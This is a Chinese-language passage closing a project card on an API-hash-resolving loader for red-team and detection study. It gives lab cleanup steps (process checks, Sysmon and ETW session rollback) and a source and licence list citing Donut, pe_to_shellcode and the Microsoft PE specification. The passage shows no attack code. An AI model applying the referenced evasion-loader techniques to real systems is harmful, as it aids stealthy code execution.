- **确认无残留进程**：`Get-Process -Name 'API哈希解析加载器' -ErrorAction SilentlyContinue` 应无输出（进程名不含 `.exe`；若你的测试另改了输出名按实际名查询）。正常/超时路径进程都会自行退出；只有自备测试载荷内调用了阻塞且进程无法返回的异常写法才可能滞留，此时在确认 PID 属于本次实验进程后用 `Stop-Process -Id <该实验进程PID>` 结束——切勿按模糊名称杀其他程序。
- **遥测配置回滚与复验**：若为观察 ETW-TI、ETW 会话或临时调整过 Sysmon 配置，先恢复测试前备份的 Sysmon 配置（例如 `sysmon64.exe -c <备份配置路径>`），停止并删除本次自建的 ETW 会话（仅针对自己创建的会话名执行 `logman stop <会话名> -ets` 与需要的 `logman delete <会话名>`），删除临时导出的 `.etl`/`.evtx` 副本，或直接回滚隔离虚拟机快照。最后复验：`Get-ChildItem -Force` 实验目录确认只剩预期保留项、`Get-Process` 无测试进程残留、再次拼接编译后的临时副本跑 `--selftest`（在删除测试二进制前做）退出 0 即完成无状态自检核对。

## 来源与许可

### 库内文件与上游归档

- 协作、格式与注释规范：[数据契约](../../../../../项目文档/数据契约.md)「代码卡」、[代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：第 2 节固定占位符、第 3 节四层合并、第 4 节 JSONL 字段、第 5 节退出码与短码、第 7.1 节分段与详尽注释、第 8 节 MSVC/Windows SDK 基线）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-183 需求行；本次按任务限制只写本卡 `.md` 文件，未改清单或 [代码卡 README](../README.md)）。
- PE 专题与检测资料：[PE 格式与加载器 README](../../../../检测响应/内存与执行环境/PE格式与加载器/README.md)、[机制与源码拆解](../../../../检测响应/内存与执行环境/PE格式与加载器/机制与源码拆解.md)（第 1、2.2、3、6、7 节：数据目录、导出三表与转发器、加载器职责）、[检测映射](../../../../检测响应/内存与执行环境/PE格式与加载器/检测映射.md)（第 1、4.2、5 节：API 解析观测层次、Y3 最小导入集与覆盖盲区）、[来源说明：PE 格式与加载器](../../../../参考资料/来源说明/红队与对抗/PE格式与加载器.md)（固定提交、许可依据与未执行声明；来源取得 2026-12-20，本次核对 2026-12-23）、[Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)、[T1620 与 T1106 反射加载和本机 API 执行注释](../../../../检测响应/内存驻留与进程执行/T1620-T1106-反射加载与本机API执行注释.md)。
- 已归档上游文本（仅静态阅读核对字段与机制，未复制上游函数实现到本卡源码；完整许可见各目录 `LICENSE` 与上述来源说明）：
  - MicrosoftDocs/win32 官方 PE/COFF 规范归档：[pe-format.md](../../../../检测响应/内存与执行环境/PE格式与加载器/上游原文/microsoft-win32/desktop-src/Debug/pe-format.md)，固定提交 `bc82a65f74ef2c4f2f44a3d7db5f7cfebfdc3583`，`ms.date` 为 `07/14/2025`；导出表 `IMAGE_EXPORT_DIRECTORY` 三表与 `Base`/`NumberOfNames`/`NumberOfFunctions` 字段、Forwarder RVA 必须位于导出表数据目录范围内、`"MYDLL.expfunc"` 与 `"MYDLL.#27"` 格式均据此核对。许可 CC BY 4.0。
  - TheWover/donut：[loader/peb.c](../../../../检测响应/内存与执行环境/PE格式与加载器/上游原文/donut/loader/peb.c)，固定提交 `47758d787209dd1744f58c140102ac91b649df16`（BSD 3-Clause，Copyright (c) 2019, TheWover, Odzhan）。参考其 `peb->Ldr`、导出三表指针转换与「`addr` 落在导出目录地址范围内即视为 forward reference 并继续解析」的结构事实。
  - hasherezade/pe_to_shellcode：[loader_v2/peb_lookup.h](../../../../检测响应/内存与执行环境/PE格式与加载器/上游原文/pe_to_shellcode/loader_v2/peb_lookup.h)，固定提交 `49ba145dac7761c63563617db8d54cde39e4149d`（BSD 2-Clause）。参考其 `__readgsqword(0x60)` 取 PEB、自定义 `LDR_DATA_TABLE_ENTRY` 布局及 `CONTAINING_RECORD`/`InMemoryOrderLinks` 遍历、`NumberOfNames` 循环与序号数组配合方式。
  - erocarrera/pefile：[pefile.py](../../../../检测响应/内存与执行环境/PE格式与加载器/上游原文/pefile/pefile.py)，固定提交 `a69af8e7e7474232b70416909fd6bc6a40207df7`（MIT）。参考其导出符号解析与转发目标规范化语义（作为独立基线对照，未调用 pefile）。
  - CTF Wiki PE 章节链接参考：[导出表.md](../../../../二进制/可执行文件/CTF-Wiki/PE/导出表.md)、[导入表.md](../../../../二进制/可执行文件/CTF-Wiki/PE/导入表.md)（导出三表字段说明与 `Name`→`Ordinal`→`AddressOfFunctions` 定位步骤；本卡仅引用链接与公开结构事实，未复制其正文）。

### 官方文档与 ATT&CK 出处（本卡按文档核对，未重新联网抓取）

| 标题 / 条目 | 发布者 | 原始地址 | 版本 / 核对依据 | 许可 |
| --- | --- | --- | --- | --- |
| PE Format（Microsoft PE and COFF Specification） | Microsoft（MicrosoftDocs/win32） | <https://github.com/MicrosoftDocs/win32> ；库内路径见上节 `pe-format.md` | 库内归档提交 `bc82a65f74ef2c4f2f44a3d7db5f7cfebfdc3583`；规范页 `ms.date 07/14/2025` | CC BY 4.0 |
| LoadLibraryExW function（`DONT_RESOLVE_DLL_REFERENCES` 标志） | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-loadlibraryexw> | Windows SDK 10.0.22621 `libloaderapi.h` 常量与官方 API 语义；本卡未实机调用验证 | 文档 CC BY 4.0（以官方页标注为准） |
| VirtualProtect / VirtualAlloc function | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect> ；<https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualalloc> | `PAGE_READWRITE`（`0x04`）、`PAGE_EXECUTE_READ`（`0x20`）、`MEM_COMMIT`/`MEM_RESERVE`/`MEM_RELEASE` 语义 | 文档 CC BY 4.0（以官方页标注为准） |
| CreateThread function | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread> | `LPTHREAD_START_ROUTINE`（`DWORD WINAPI(LPVOID)`）入口签名与当前进程线程语义 | 文档 CC BY 4.0（以官方页标注为准） |
| Windows SDK / MSVC 下载与版本说明 | Microsoft | <https://learn.microsoft.com/zh-tw/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621 基线、MSVC 19.3x（VS 2022 17.x），依 D02 第 8 节基线 | 见对应官方页面 |
| MITRE ATT&CK T1027.007 Dynamic API Resolution | The MITRE Corporation | <https://attack.mitre.org/techniques/T1027/007/> | 编号与技术名按清单及 ATT&CK 命名（Obfuscated Files or Information: Dynamic API Resolution） | CC BY-SA 4.0（编号与名称仅作出处标注） |
| MITRE ATT&CK T1106 Native API | The MITRE Corporation | <https://attack.mitre.org/techniques/T1106/> | 编号与技术名；Win32 与本机 API 口径差异已在正文第 5 条说明 | CC BY-SA 4.0（编号与名称仅作出处标注） |

### 许可

本卡文字与第 1–12 段 C++17 源码为项目原创内容，采用 MIT 许可（项目补写，编写日期 2026-12-23）。代码按公开 PE 格式规范与 Windows API 文档独立编写，仅借鉴了 Donut、pe_to_shellcode 等公开实现中的通用结构访问思路（未逐行复制上游源码；上述上游项目分别按 BSD 3-Clause、BSD 2-Clause、MIT 授权，规范文本 CC BY 4.0）。文中 Microsoft API、结构体与事件名称、MITRE ATT&CK 编号和 URL 归各自发布方所有，仅作事实说明与出处标注。示例时间戳、`names_scanned`/`modules`/`named` 计数与 `thread_exit_code` 均为静态推导或虚构示意值，不含真实 C2 地址、令牌、凭据、密钥、真实主机信息或可执行恶意样本。

取得日期：库内归档来源 2026-12-20（沿用来源说明记录），本卡文档核对日期 2026-12-23。



